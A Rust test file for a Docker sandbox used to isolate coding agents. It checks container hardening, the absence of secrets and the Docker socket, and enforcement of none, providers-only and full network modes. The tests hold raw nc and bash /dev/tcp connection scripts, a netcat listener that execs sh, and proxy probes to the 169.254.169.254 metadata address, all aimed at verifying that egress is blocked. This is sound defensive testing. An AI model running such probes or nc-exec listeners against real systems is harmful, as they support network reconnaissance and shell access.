//! Headless tests for Package R6: ephemeral container sandboxes ("Safe YOLO").
//!
//! Run pure settings tests directly via `cargo test --locked --test sandbox`.
//! Run the live Docker proofs against Alpine and Debian via
//! `scripts/remote-bench/sandbox.sh`.
#![cfg(unix)]

mod common;

use std::fs;
use std::io::{BufReader, Write};
use std::path::{Path, PathBuf};
use std::process::{Child, ChildStdin, ChildStdout, Command, Stdio};
use std::time::{Duration, Instant};

use align52_core::sandbox::{CreateRequest, Manager, ProxyStartOptions, SandboxState, container};
use align52_proto::mux::{self, Frame, Kind, Message};
use align52_proto::rollout::{self, Probe};
use align52_proto::target::{self, Hop, Runtime};
use align52_proto::{
    Auth, CallId, Code, Control, Decoder, DeviceId, Frame as CoreFrame, Hello, Outcome, ProjectId,
    Register, Request, Role, SandboxNetwork, Secret, StreamId, TerminalId, Uuid, Versions,
    encode_control, encode_data,
};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};

// ── Non-Docker core settings proof ───────────────────────────────────────────────────────────────

#[test]
fn sandbox_project_settings_persist_validate_and_clear() {
    let dir = common::Folder::new("sb-prefs");
    let repo = dir.0.join("repo");
    init_git_repo(&repo);

    let core = common::Core::start(&dir.0);
    let mut dev = common::Watch::new(core.device());
    let pid = ProjectId::mint();
    assert!(matches!(
        dev.raw("project.add", json!({ "id": pid, "folder": repo })),
        Outcome::Ok(_)
    ));

    // Invalid image refused without modifying the project.
    let Outcome::Err(err) = dev.raw(
        "put",
        json!({
            "c": "projects",
            "id": pid,
            "patch": { "sandbox_image": "--privileged" }
        }),
    ) else {
        panic!("expected invalid sandbox_image to be rejected");
    };
    assert_eq!(err.code, Code::Invalid);

    // Valid image + network saved and reflected in project records.
    assert!(matches!(
        dev.raw(
            "put",
            json!({
                "c": "projects",
                "id": pid,
                "patch": { "sandbox_image": "  debian:bookworm  ", "sandbox_network": "none" }
            }),
        ),
        Outcome::Ok(_)
    ));
    dev.until("sandbox settings saved", |r| {
        r.projects.get(&pid).is_some_and(|p| {
            p.sandbox_image.as_deref() == Some("debian:bookworm")
                && p.sandbox_network == Some(SandboxNetwork::None)
        })
    });

    // Empty sandbox_image clears the setting back to None.
    assert!(matches!(
        dev.raw(
            "put",
            json!({
                "c": "projects",
                "id": pid,
                "patch": { "sandbox_image": "", "sandbox_network": "providers" }
            }),
        ),
        Outcome::Ok(_)
    ));
    dev.until("sandbox image cleared", |r| {
        r.projects.get(&pid).is_some_and(|p| {
            p.sandbox_image.is_none() && p.sandbox_network == Some(SandboxNetwork::Providers)
        })
    });
}

// ── Helpers for headless Docker proofs ───────────────────────────────────────────────────────────

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .current_dir(dir)
        .args(args)
        .env("GIT_AUTHOR_NAME", "Align52 Test")
        .env("GIT_AUTHOR_EMAIL", "test@align52.invalid")
        .env("GIT_COMMITTER_NAME", "Align52 Test")
        .env("GIT_COMMITTER_EMAIL", "test@align52.invalid")
        .output()
        .expect("git invocation");
    assert!(
        out.status.success(),
        "git {:?} failed: {}",
        args,
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_owned()
}

fn init_git_repo(dir: &Path) {
    fs::create_dir_all(dir).unwrap();
    git(dir, &["init", "-b", "main"]);
    fs::write(dir.join("hello.txt"), "initial line\n").unwrap();
    git(dir, &["add", "hello.txt"]);
    git(dir, &["commit", "-m", "Initial commit"]);
}

fn docker(args: &[&str]) -> std::process::Output {
    Command::new("docker")
        .args(args)
        .output()
        .expect("docker command")
}

fn docker_ok(args: &[&str]) -> String {
    let out = docker(args);
    assert!(
        out.status.success(),
        "docker {:?} failed: stdout={} stderr={}",
        args,
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_owned()
}

fn container_exists(name: &str) -> bool {
    docker(&["inspect", "--", name]).status.success()
}

fn network_exists(name: &str) -> bool {
    docker(&["network", "inspect", "--", name]).status.success()
}

struct DockerGuard {
    containers: Vec<String>,
    networks: Vec<String>,
    images: Vec<String>,
}

impl DockerGuard {
    fn new() -> Self {
        Self {
            containers: Vec::new(),
            networks: Vec::new(),
            images: Vec::new(),
        }
    }
    fn container(&mut self, name: impl Into<String>) -> String {
        let s = name.into();
        self.containers.push(s.clone());
        s
    }
    fn network(&mut self, name: impl Into<String>) -> String {
        let s = name.into();
        self.networks.push(s.clone());
        s
    }
    fn image(&mut self, name: impl Into<String>) -> String {
        let s = name.into();
        self.images.push(s.clone());
        s
    }
}

impl Drop for DockerGuard {
    fn drop(&mut self) {
        for c in &self.containers {
            let _ = docker(&["rm", "-f", "--", c]);
        }
        for n in &self.networks {
            let _ = docker(&["network", "rm", "--", n]);
        }
        for i in &self.images {
            let _ = docker(&["rmi", "-f", "--", i]);
        }
    }
}

struct Artifacts {
    dir: PathBuf,
    build: String,
    x86_sha: String,
    arm_sha: String,
    manifest: Value,
}

impl Artifacts {
    fn from_env(var: &str) -> Self {
        let dir = PathBuf::from(
            std::env::var(var)
                .unwrap_or_else(|_| panic!("Set {var} (run via scripts/remote-bench/sandbox.sh)")),
        );
        let manifest: Value =
            serde_json::from_slice(&fs::read(dir.join("manifest.json")).unwrap()).unwrap();
        let build = manifest["build"].as_str().unwrap().to_owned();
        let zero = "0".repeat(64);
        let x86_sha = manifest["targets"]["x86_64-unknown-linux-musl"]["binary"]["sha256"]
            .as_str()
            .unwrap_or(&zero)
            .to_owned();
        let arm_sha = manifest["targets"]["aarch64-unknown-linux-musl"]["binary"]["sha256"]
            .as_str()
            .unwrap_or(&zero)
            .to_owned();
        Self {
            dir,
            build,
            x86_sha,
            arm_sha,
            manifest,
        }
    }

    fn gzip_bytes(&self, arch: &str) -> Vec<u8> {
        let entry = &self.manifest["targets"][format!("{arch}-unknown-linux-musl")]["gzip"];
        let bytes = fs::read(self.dir.join(entry["file"].as_str().unwrap())).unwrap();
        let digest: String = Sha256::digest(&bytes)
            .iter()
            .map(|b| format!("{b:02x}"))
            .collect();
        assert_eq!(digest, entry["sha256"].as_str().unwrap());
        bytes
    }
}

/// Minimal mux + core protocol driver for verifying rollout, agents.detect,
/// surviving sessions and terminals inside a real sandbox container.
struct SandboxMux {
    child: Child,
    input: Option<ChildStdin>,
    output: BufReader<ChildStdout>,
    decoder: Decoder,
    control_queue: Vec<Message>,
    core_frames: Vec<CoreFrame>,
    next_id: u32,
    link_id: Option<Uuid>,
    _watchdog: common::Watchdog,
}

impl SandboxMux {
    fn rollout_and_connect(container_name: &str, artifacts: &Artifacts) -> Self {
        Self::connect_with_deadline(container_name, artifacts, Duration::from_secs(60))
    }

    fn connect_with_deadline(
        container_name: &str,
        artifacts: &Artifacts,
        deadline: Duration,
    ) -> Self {
        let hop = Hop::Docker {
            container: container_name.to_owned(),
            runtime: Runtime::Docker,
        };
        let cmd_args = rollout::command(&artifacts.build, &artifacts.x86_sha, &artifacts.arm_sha);
        let argv = target::compose(std::slice::from_ref(&hop), &cmd_args).unwrap();
        let mut child = Command::new(&argv[0])
            .args(&argv[1..])
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        let watchdog = common::Watchdog::patient(&child, deadline, Default::default());
        let mut input = child.stdin.take().unwrap();
        let mut output = BufReader::new(child.stdout.take().unwrap());

        match rollout::probe(&mut output).expect("rollout probe") {
            Probe::Ready => {}
            Probe::NeedArm => {
                let gz = artifacts.gzip_bytes("aarch64");
                input.write_all(&(gz.len() as u64).to_be_bytes()).unwrap();
                input.write_all(&gz).unwrap();
                input.flush().unwrap();
                assert_eq!(rollout::probe(&mut output).unwrap(), Probe::Ready);
            }
            Probe::NeedX86 => {
                let gz = artifacts.gzip_bytes("x86_64");
                input.write_all(&(gz.len() as u64).to_be_bytes()).unwrap();
                input.write_all(&gz).unwrap();
                input.flush().unwrap();
                assert_eq!(rollout::probe(&mut output).unwrap(), Probe::Ready);
            }
        }

        let mut mux = Self {
            child,
            input: Some(input),
            output,
            decoder: Decoder::new(),
            control_queue: Vec::new(),
            core_frames: Vec::new(),
            next_id: 0,
            link_id: None,
            _watchdog: watchdog,
        };
        mux.send_mux(
            mux::Control::encode(Message::Hello {
                build: artifacts.build.clone(),
            })
            .unwrap(),
        );
        let machine = mux.next_control();
        let Message::Machine { build, link, .. } = machine else {
            panic!("expected machine message from sandbox mux");
        };
        assert_eq!(build, artifacts.build);
        mux.link_id = link;

        mux.send_mux(Frame::empty(1, Kind::Open));
        let mut hello = Vec::new();
        encode_control(
            &Control::Hello(Hello {
                v: Versions(1, 1),
                role: Role::Host,
                client: "sandbox-test".into(),
                auth: Some(Auth::Device {
                    device: DeviceId::mint(),
                    key: Secret([0x11; 32]),
                    register: Some(Register {
                        name: "sandbox-test".into(),
                    }),
                }),
                abilities: vec![],
            }),
            &mut hello,
        )
        .unwrap();
        mux.send_core_bytes(hello);
        loop {
            let f = mux.next_core_frame();
            if let CoreFrame::Control(Control::Welcome(w)) = f {
                assert_eq!(w.build, artifacts.build);
                break;
            }
        }
        mux
    }

    fn send_mux(&mut self, frame: Frame) {
        let pipe = self.input.as_mut().unwrap();
        frame.write(&mut *pipe).unwrap();
        pipe.flush().unwrap();
    }

    fn send_core_bytes(&mut self, bytes: Vec<u8>) {
        self.send_mux(Frame {
            channel: 1,
            kind: Kind::Data,
            payload: bytes,
        });
    }

    fn pump_one(&mut self) {
        let frame = Frame::read(&mut self.output)
            .unwrap()
            .expect("mux closed unexpectedly");
        if frame.channel == 0 {
            if frame.kind == Kind::Control {
                self.control_queue
                    .push(mux::Control::decode(&frame).unwrap());
            }
            return;
        }
        if frame.channel == 1 && frame.kind == Kind::Data {
            self.decoder.push(&frame.payload);
            self.send_mux(Frame::empty(1, Kind::Ack));
            while let Some(cf) = self.decoder.next_frame().unwrap() {
                self.core_frames.push(cf);
            }
        }
    }

    fn next_control(&mut self) -> Message {
        loop {
            if !self.control_queue.is_empty() {
                return self.control_queue.remove(0);
            }
            self.pump_one();
        }
    }

    fn next_core_frame(&mut self) -> CoreFrame {
        loop {
            if !self.core_frames.is_empty() {
                return self.core_frames.remove(0);
            }
            self.pump_one();
        }
    }

    fn call_raw(&mut self, name: &str, args: Value) -> Value {
        self.try_call(name, args)
            .unwrap_or_else(|e| panic!("call {name} failed: {e:?}"))
    }

    fn try_call(&mut self, name: &str, args: Value) -> Result<Value, align52_proto::call::Error> {
        self.next_id += 1;
        let id = self.next_id;
        let mut bytes = Vec::new();
        encode_control(
            &Control::Call(Request {
                id: CallId(id),
                name: name.to_owned(),
                args,
            }),
            &mut bytes,
        )
        .unwrap();
        self.send_core_bytes(bytes);
        loop {
            match self.next_core_frame() {
                CoreFrame::Control(Control::Reply(r)) if r.id.0 == id => {
                    return match r.outcome {
                        Outcome::Ok(val) => Ok(val),
                        Outcome::Err(e) => Err(e),
                    };
                }
                _ => {}
            }
        }
    }

    fn send_stream_data(&mut self, stream: u32, data: &[u8]) {
        let mut wire = Vec::new();
        encode_data(StreamId(stream), data, &mut wire).unwrap();
        self.send_core_bytes(wire);
    }

    fn wait_screen(&mut self, stream: u32, needle: &[u8], buf: &mut Vec<u8>) {
        let deadline = Instant::now() + Duration::from_secs(20);
        while !buf.windows(needle.len()).any(|w| w == needle) {
            assert!(
                Instant::now() < deadline,
                "timed out waiting for {:?}",
                String::from_utf8_lossy(needle)
            );
            if let CoreFrame::Data(d) = self.next_core_frame()
                && d.s.0 == stream
            {
                buf.extend_from_slice(&d.bytes);
            }
        }
    }

    fn disconnect(mut self) {
        self.send_mux(Frame::empty(1, Kind::Close));
        self.input.take();
        let _ = self.child.wait();
    }
}

impl Drop for SandboxMux {
    fn drop(&mut self) {
        self.input.take();
        let _ = self.child.kill();
        let _ = self.child.wait();
    }
}

/// Runs a raw TCP request from inside either Alpine (`nc`) or Debian (`bash /dev/tcp`).
fn tcp_probe_in_container(
    container_name: &str,
    host: &str,
    port: u16,
    request: &str,
) -> (bool, String) {
    let script = r#"
host=$1
port=$2
req=$3
if command -v nc >/dev/null 2>&1; then
    printf '%b' "$req" | nc -w 3 "$host" "$port" 2>&1
else
    bash -c 'exec 3<>/dev/tcp/"$1"/"$2" && printf "%b" "$3" >&3 && timeout 3 cat <&3 2>&1' _ "$host" "$port" "$req" 2>&1
fi
"#;
    let out = docker(&[
        "exec",
        "--",
        container_name,
        "sh",
        "-c",
        script,
        "probe",
        host,
        &port.to_string(),
        request,
    ]);
    let combined = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    (out.status.success(), combined)
}

/// Tests HTTP CONNECT through the container's own `HTTPS_PROXY` env var.
fn proxy_connect_probe(
    container_name: &str,
    target_host_port: &str,
    inner_http: Option<&str>,
) -> (bool, String) {
    let script = r#"
set -eu
target=$1
inner=${2:-}
proxy=${HTTPS_PROXY:-}
[ -n "$proxy" ] || { echo "NO_PROXY_ENV" >&2; exit 2; }
hp=${proxy#http://}
phost=${hp%:*}
pport=${hp#*:}
req="CONNECT ${target} HTTP/1.1\r\nHost: ${target}\r\n\r\n${inner}"
if command -v nc >/dev/null 2>&1; then
    printf '%b' "$req" | nc -w 4 "$phost" "$pport" 2>&1
else
    bash -c 'exec 3<>/dev/tcp/"$1"/"$2" && printf "%b" "$3" >&3 && timeout 4 cat <&3' _ "$phost" "$pport" "$req" 2>&1
fi
"#;
    let out = docker(&[
        "exec",
        "--",
        container_name,
        "sh",
        "-c",
        script,
        "proxy-probe",
        target_host_port,
        inner_http.unwrap_or(""),
    ]);
    let combined = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    (out.status.success(), combined)
}

fn ensure_nonroot_alpine_image(guard: &mut DockerGuard) -> String {
    let short = &Uuid::new_v4().simple().to_string()[..8];
    let tag = guard.image(format!("{}nonroot:{short}", container::name_prefix()));
    let builder = guard.container(format!("{}img-{short}", container::name_prefix()));
    docker_ok(&[
        "run",
        "--rm",
        "-d",
        "--name",
        &builder,
        "--network=none",
        "--entrypoint",
        "sleep",
        "alpine:latest",
        "180",
    ]);
    docker_ok(&["exec", &builder, "adduser", "-D", "-u", "1000", "dev"]);
    docker_ok(&["commit", "--change", "USER dev", &builder, &tag]);
    docker_ok(&["rm", "-f", "--", &builder]);
    tag
}

fn start_mock_http_server(
    guard: &mut DockerGuard,
    network: &str,
    name: &str,
    body: &str,
) -> String {
    let cname = guard.container(name.to_owned());
    let resp = format!(
        "HTTP/1.1 200 OK\\r\\nContent-Length: {}\\r\\nConnection: close\\r\\n\\r\\n{}",
        body.len(),
        body
    );
    // BusyBox nc loops serving one response per connection; zero network pull required.
    let serve = format!(
        "trap 'exit 0' TERM INT; while :; do nc -l -p 8443 -e sh -c 'printf \"{resp}\"'; done"
    );
    docker_ok(&[
        "run",
        "-d",
        "--rm",
        "--name",
        &cname,
        "--label",
        "com.align52.test=1",
        "--network",
        network,
        "--entrypoint",
        "sh",
        "alpine:latest",
        "-c",
        &serve,
    ]);
    // Wait until listening on 8443.
    let ip_fmt = format!("{{{{(index .NetworkSettings.Networks \"{network}\").IPAddress}}}}");
    let ip = docker_ok(&["inspect", "--format", &ip_fmt, "--", &cname]);
    assert!(!ip.is_empty());
    let deadline = Instant::now() + Duration::from_secs(5);
    loop {
        let probe = docker(&[
            "exec",
            "--",
            &cname,
            "sh",
            "-c",
            "printf 'GET / HTTP/1.1\\r\\nHost: localhost\\r\\n\\r\\n' | nc -w 1 127.0.0.1 8443",
        ]);
        if probe.status.success() && String::from_utf8_lossy(&probe.stdout).contains(body) {
            break;
        }
        assert!(
            Instant::now() < deadline,
            "mock server {cname} failed to start"
        );
        std::thread::sleep(Duration::from_millis(50));
    }
    ip
}

// ── Proof 1: Isolation, rollout, non-root user, missing agent and a working terminal ──────────────

#[test]
#[ignore = "run via scripts/remote-bench/sandbox.sh"]
fn alpine_and_debian_isolation_and_rollout() {
    let artifacts = Artifacts::from_env("A52RT_ARTIFACTS");
    let mut guard = DockerGuard::new();
    let nonroot_alpine = ensure_nonroot_alpine_image(&mut guard);

    let fake_home = std::env::var("HOME").unwrap();
    let secret_marker = Path::new(&fake_home).join("laptop-home-secret.txt");
    fs::write(&secret_marker, "never-mount-laptop-home").unwrap();

    for (image, expect_nonroot) in [
        ("alpine:latest", false),
        ("debian:bookworm", false),
        (nonroot_alpine.as_str(), true),
    ] {
        let data = common::Folder::new("sb-iso");
        let repo = data.0.join("repo");
        init_git_repo(&repo);

        let manager =
            Manager::new(data.0.join("data"), env!("CARGO_BIN_EXE_align52").into()).unwrap();
        let rec = manager
            .create(CreateRequest {
                project_id: ProjectId::mint(),
                project_name: "demo".into(),
                repo: repo.clone(),
                image: image.into(),
                network: SandboxNetwork::None,
                runtime: Some(Runtime::Docker),
                agent: Some("claude".into()),
                artifacts_dir: Some(artifacts.dir.clone()),
                expected_build: artifacts.build.clone(),
                proxy_options: ProxyStartOptions::default(),
            })
            .unwrap();
        guard.container(rec.container.clone());

        // Inspect Docker security flags.
        let inspected: Value =
            serde_json::from_str(&docker_ok(&["inspect", "--", &rec.container])).unwrap();
        let host_cfg = &inspected[0]["HostConfig"];
        let limits = container::WorkspaceLimits::read(Runtime::Docker).unwrap();
        assert_eq!(host_cfg["Memory"], limits.memory);
        assert_eq!(host_cfg["MemorySwap"], limits.memory);
        assert_eq!(host_cfg["LogConfig"]["Type"], "none");
        assert_eq!(host_cfg["NanoCpus"], limits.cpus * 1_000_000_000);
        assert_eq!(host_cfg["PidsLimit"], 4096);
        for mount in ["/tmp", "/var/tmp"] {
            let options = host_cfg["Tmpfs"][mount].as_str().unwrap();
            assert!(options.split(',').any(|o| o == "exec"));
            assert!(options.contains(&format!("size={}", limits.memory / 2)));
        }
        assert!(
            host_cfg["Tmpfs"]
                .as_object()
                .unwrap()
                .values()
                .all(|v| v.as_str().unwrap().contains("size="))
        );
        assert!(
            manager
                .diff(rec.id, None)
                .unwrap_err()
                .contains("End the sandbox")
        );
        assert_eq!(
            host_cfg["AutoRemove"].as_bool(),
            Some(true),
            "{image}: --rm"
        );
        assert_eq!(
            host_cfg["Privileged"].as_bool(),
            Some(false),
            "{image}: no privileged"
        );
        assert_eq!(
            host_cfg["ReadonlyRootfs"].as_bool(),
            Some(true),
            "{image}: read-only rootfs"
        );
        let cap_drop = host_cfg["CapDrop"].as_array().unwrap();
        assert!(
            cap_drop.iter().any(|c| c.as_str() == Some("ALL")),
            "{image}: --cap-drop=ALL"
        );
        let mounts = inspected[0]["Mounts"].as_array().unwrap();
        for m in mounts {
            let dest = m["Destination"].as_str().unwrap_or("");
            assert!(
                dest == "/work" || dest == "/work/.git",
                "{image}: unexpected bind mount {dest}"
            );
            assert!(
                !dest.contains("docker.sock"),
                "{image}: docker socket must never be mounted"
            );
        }

        // Verify kernel capabilities, NoNewPrivs, user, invisible laptop home, read-only outside /work.
        let check = docker_ok(&[
            "exec",
            "--",
            &rec.container,
            "sh",
            "-ec",
            r#"
            uid=$(id -u)
            capeff=$(awk '/^CapEff:/{print $2}' /proc/self/status)
            nnp=$(awk '/^NoNewPrivs:/{print $2}' /proc/self/status)
            echo "UID=$uid"
            echo "CAPEFF=$capeff"
            echo "NNP=$nnp"
            [ ! -e /var/run/docker.sock ]
            [ ! -e "$1" ]
            [ -z "${SSH_AUTH_SOCK:-}" ]
            [ -z "${ANTHROPIC_API_KEY:-}" ]
            [ -z "${OPENAI_API_KEY:-}" ]
            [ ! -s /work/.git ]
            if touch /outside-write-attempt 2>/dev/null; then echo "OUTSIDE_WROTE"; exit 1; fi
            if rm -f /work/.git 2>/dev/null; then echo "GIT_MASK_REMOVED"; exit 1; fi
            echo "from-$2" > /work/inside.txt
            "#,
            "verify",
            secret_marker.to_str().unwrap(),
            image,
        ]);
        assert!(
            check.contains("CAPEFF=0000000000000000"),
            "{image}: {check}"
        );
        assert!(check.contains("NNP=1"), "{image}: {check}");
        if expect_nonroot {
            assert!(
                check.contains("UID=1000"),
                "{image}: non-root UID expected, got {check}"
            );
        }
        // Main repo must NOT have inside.txt while sandbox runs.
        assert!(!repo.join("inside.txt").exists());
        assert!(Path::new(&rec.workdir.path).join("inside.txt").exists());

        // Roll out the real Linux core and check the agents installed in the container.
        let mut mux = SandboxMux::rollout_and_connect(&rec.container, &artifacts);
        let detected = mux.call_raw(
            "agents.detect",
            json!({ "agents": ["claude", "codex"], "unchecked": true }),
        );
        let agents = detected["agents"].as_array().unwrap();
        assert!(!agents.is_empty());
        for a in agents {
            assert_eq!(
                a["installed"].as_bool(),
                Some(false),
                "{image}: unexpected agent installed"
            );
        }

        // Bind the mux and open a project terminal.
        let link = mux.link_id.expect("mux link id");
        let _ = mux.call_raw("remote.bind", json!({ "link": link }));
        let work_pid = ProjectId::mint();
        let _ = mux.call_raw("project.add", json!({ "id": work_pid, "folder": "/work" }));
        let _ = mux.call_raw("sub", json!({ "collections": ["terminals", "sessions"] }));
        let term_id = TerminalId::mint();
        let opened = mux.call_raw(
            "terminal.open",
            json!({ "id": term_id, "cols": 100, "rows": 30, "credit": 400000, "start": { "project": work_pid } }),
        );
        let stream = opened["s"].as_u64().unwrap() as u32;
        let mut screen = Vec::new();
        mux.send_stream_data(stream, b"stty -echo; printf 'sb-ready\\n'\n");
        mux.wait_screen(stream, b"sb-ready", &mut screen);

        mux.disconnect();
        let ended = manager
            .end(rec.id)
            .unwrap()
            .expect("dirty sandbox awaits settle");
        assert!(!container_exists(&rec.container));
        let settled = manager.settle(ended.id, false).unwrap();
        assert_eq!(settled.outcome, "discarded");
        assert!(!Path::new(&rec.workdir.path).exists());
    }
}

// ── Proof 2: Network choices (none, providers, full) enforced inside container ───────────────────

#[test]
#[ignore = "run via scripts/remote-bench/sandbox.sh"]
fn network_choices_are_enforced_on_alpine_and_debian() {
    let prod_artifacts = Artifacts::from_env("A52RT_ARTIFACTS");
    let fixture_artifacts = Artifacts::from_env("A52RT_FIXTURE_ARTIFACTS");
    let mut guard = DockerGuard::new();

    let suffix = &Uuid::new_v4().simple().to_string()[..8];
    let ext_net = guard.network(format!("{}ext-{suffix}", container::name_prefix()));
    docker_ok(&[
        "network",
        "create",
        "--label",
        "com.align52.test=1",
        &ext_net,
    ]);
    let allow_host = format!("{}allow-{suffix}", container::name_prefix());
    let deny_host = format!("{}deny-{suffix}", container::name_prefix());
    let allow_ip = start_mock_http_server(&mut guard, &ext_net, &allow_host, "MOCK_PROVIDER_OK");
    let _deny_ip = start_mock_http_server(&mut guard, &ext_net, &deny_host, "FORBIDDEN_HOST_BODY");

    for image in ["alpine:latest", "debian:bookworm"] {
        let data = common::Folder::new("sb-net");
        let repo = data.0.join("repo");
        init_git_repo(&repo);
        let manager =
            Manager::new(data.0.join("data"), env!("CARGO_BIN_EXE_align52").into()).unwrap();

        // Each network runs a real terminal and settles its changes both ways across the two images.
        let settle = |rec: &align52_core::sandbox::SandboxRecord,
                      artifacts: &Artifacts,
                      file: &str| {
            let mut mux = SandboxMux::rollout_and_connect(&rec.container, artifacts);
            let work = ProjectId::mint();
            let id = mux.call_raw("project.add", json!({"id":work,"folder":"/work"}));
            let opened = mux.call_raw("terminal.open", json!({
                "id":TerminalId::mint(), "cols":80, "rows":24, "credit":131072, "start":{"project":id}
            }));
            let stream = opened["s"].as_u64().unwrap() as u32;
            if rec.network == SandboxNetwork::Providers {
                // A custom address must be refused before the agent or a network request starts.
                let error = mux.try_call("put", json!({"c":"prefs","id":"agent_commands","patch":[
                    {"agent":"claude","command":"ANTHROPIC_BASE_URL=https://custom.invalid claude"}
                ]})).unwrap_err();
                assert_eq!(
                    error.message,
                    "The Provider only sandbox network refuses a custom model address."
                );
            }
            let denied = match rec.network {
                SandboxNetwork::None => Some((
                    "SERVER=https://custom.invalid claude",
                    "The No network sandbox refuses a start command that names an address.",
                )),
                SandboxNetwork::Providers => Some((
                    "ANTHROPIC_BASE_URL=https://custom.invalid claude",
                    "The Provider only sandbox network refuses a custom model address.",
                )),
                SandboxNetwork::Full => None,
            };
            if let Some((command, reason)) = denied {
                let capture = json!({"id":align52_proto::ThoughtId::mint(),"agent":"claude","source":"typed","strokes":[],"text":"","project_id":id});
                let error = mux.try_call("remote.capture", json!({
                    "capture":capture, "commands":[{"agent":"claude","command":command,"omitted":false}]
                })).unwrap_err();
                assert_eq!(error.message, reason);
                assert_eq!(mux.call_raw("core.status", json!({}))["terminals"], 1);
            }
            let command = format!("echo complete > /work/{file} && printf 'settled-%s\\n' ready\n");
            let mut screen = vec![];
            mux.send_stream_data(stream, command.as_bytes());
            mux.wait_screen(stream, b"settled-ready", &mut screen);
            mux.disconnect();
            assert!(manager.end(rec.id).unwrap().is_some());
            let keep = image == "alpine:latest";
            assert_eq!(
                manager.settle(rec.id, keep).unwrap().outcome,
                if keep { "kept" } else { "discarded" }
            );
            assert_eq!(repo.join(file).exists(), keep);
            assert!(!Path::new(&rec.workdir.path).exists());
        };

        // 1. Network = none: request to mock server IP fails from inside.
        let sb_none = manager
            .create(CreateRequest {
                project_id: ProjectId::mint(),
                project_name: "net-none".into(),
                repo: repo.clone(),
                image: image.into(),
                network: SandboxNetwork::None,
                runtime: Some(Runtime::Docker),
                agent: None,
                artifacts_dir: Some(prod_artifacts.dir.clone()),
                expected_build: prod_artifacts.build.clone(),
                proxy_options: ProxyStartOptions::default(),
            })
            .unwrap();
        guard.container(sb_none.container.clone());
        let (ok, out) = tcp_probe_in_container(
            &sb_none.container,
            &allow_ip,
            8443,
            "GET / HTTP/1.1\\r\\nHost: test\\r\\n\\r\\n",
        );
        assert!(
            !ok || !out.contains("MOCK_PROVIDER_OK"),
            "{image} none must block egress: {out}"
        );
        settle(&sb_none, &prod_artifacts, "none.txt");
        assert!(!container_exists(&sb_none.container));

        // 2. Network = providers (fixture allowlist on test network):
        //    - Direct non-proxy request to allow_ip FAILS (--internal network!).
        //    - Proxied request to disallowed sibling, example.com, 127.0.0.1, 169.254.169.254 returns 403.
        //    - Proxied request to allowed mock provider succeeds with 200 + MOCK_PROVIDER_OK.
        let sb_prov = manager
            .create(CreateRequest {
                project_id: ProjectId::mint(),
                project_name: "net-prov".into(),
                repo: repo.clone(),
                image: image.into(),
                network: SandboxNetwork::Providers,
                runtime: Some(Runtime::Docker),
                agent: None,
                artifacts_dir: Some(fixture_artifacts.dir.clone()),
                expected_build: fixture_artifacts.build.clone(),
                proxy_options: ProxyStartOptions {
                    external_network: Some(ext_net.clone()),
                    allow_hosts: vec![format!("{allow_host}:8443")],
                },
            })
            .unwrap();
        guard.container(sb_prov.container.clone());
        if let Some(px) = &sb_prov.proxy_container {
            guard.container(px.clone());
        }
        if let Some(net) = &sb_prov.internal_network {
            guard.network(net.clone());
        }

        // Direct egress bypassing proxy MUST fail (--internal network).
        let (direct_ok, direct_out) = tcp_probe_in_container(
            &sb_prov.container,
            &allow_ip,
            8443,
            "GET / HTTP/1.1\\r\\nHost: direct\\r\\n\\r\\n",
        );
        assert!(
            !direct_ok || !direct_out.contains("MOCK_PROVIDER_OK"),
            "{image} providers must block direct bypass: {direct_out}"
        );

        // Disallowed hosts through proxy MUST return 403 Forbidden.
        for bad in [
            "example.com:443",
            "127.0.0.1:443",
            "169.254.169.254:80",
            &format!("{deny_host}:8443"),
        ] {
            let (_, resp) = proxy_connect_probe(&sb_prov.container, bad, None);
            assert!(
                resp.contains("403 Forbidden"),
                "{image} providers proxy must refuse {bad}, got: {resp}"
            );
        }

        // Allowed provider host through proxy MUST succeed and reach mock provider.
        let (_, good_resp) = proxy_connect_probe(
            &sb_prov.container,
            &format!("{allow_host}:8443"),
            Some("GET / HTTP/1.1\\r\\nHost: provider\\r\\n\\r\\n"),
        );
        assert!(
            good_resp.contains("200 Connection Established")
                && good_resp.contains("MOCK_PROVIDER_OK"),
            "{image} providers proxy must permit allowed provider, got: {good_resp}"
        );

        let px_name = sb_prov.proxy_container.clone().unwrap();
        let net_name = sb_prov.internal_network.clone().unwrap();
        settle(&sb_prov, &fixture_artifacts, "providers.txt");
        assert!(!container_exists(&sb_prov.container));
        assert!(!container_exists(&px_name));
        assert!(!network_exists(&net_name));

        // 2b. Verify production (non-fixture) Linux proxy binary also starts cleanly and denies example.com:443.
        if image == "alpine:latest" {
            let sb_prod = manager
                .create(CreateRequest {
                    project_id: ProjectId::mint(),
                    project_name: "net-prod".into(),
                    repo: repo.clone(),
                    image: image.into(),
                    network: SandboxNetwork::Providers,
                    runtime: Some(Runtime::Docker),
                    agent: None,
                    artifacts_dir: Some(prod_artifacts.dir.clone()),
                    expected_build: prod_artifacts.build.clone(),
                    proxy_options: ProxyStartOptions::default(),
                })
                .unwrap();
            guard.container(sb_prod.container.clone());
            if let Some(px) = &sb_prod.proxy_container {
                guard.container(px.clone());
            }
            if let Some(net) = &sb_prod.internal_network {
                guard.network(net.clone());
            }
            let (_, resp) = proxy_connect_probe(&sb_prod.container, "example.com:443", None);
            assert!(
                resp.contains("403 Forbidden"),
                "production proxy must reject example.com:443, got: {resp}"
            );
            assert!(manager.end(sb_prod.id).unwrap().is_none());
            assert!(!container_exists(&sb_prod.container));
        }

        // Full shares the private workspace network. Production CONNECT rejects private peers.
        let sb_full = manager
            .create(CreateRequest {
                project_id: ProjectId::mint(),
                project_name: "net-full".into(),
                repo: repo.clone(),
                image: image.into(),
                network: SandboxNetwork::Full,
                runtime: Some(Runtime::Docker),
                agent: None,
                artifacts_dir: Some(prod_artifacts.dir.clone()),
                expected_build: prod_artifacts.build.clone(),
                proxy_options: ProxyStartOptions {
                    external_network: Some(ext_net.clone()),
                    ..Default::default()
                },
            })
            .unwrap();
        guard.container(sb_full.container.clone());
        let (_, full_out) = tcp_probe_in_container(
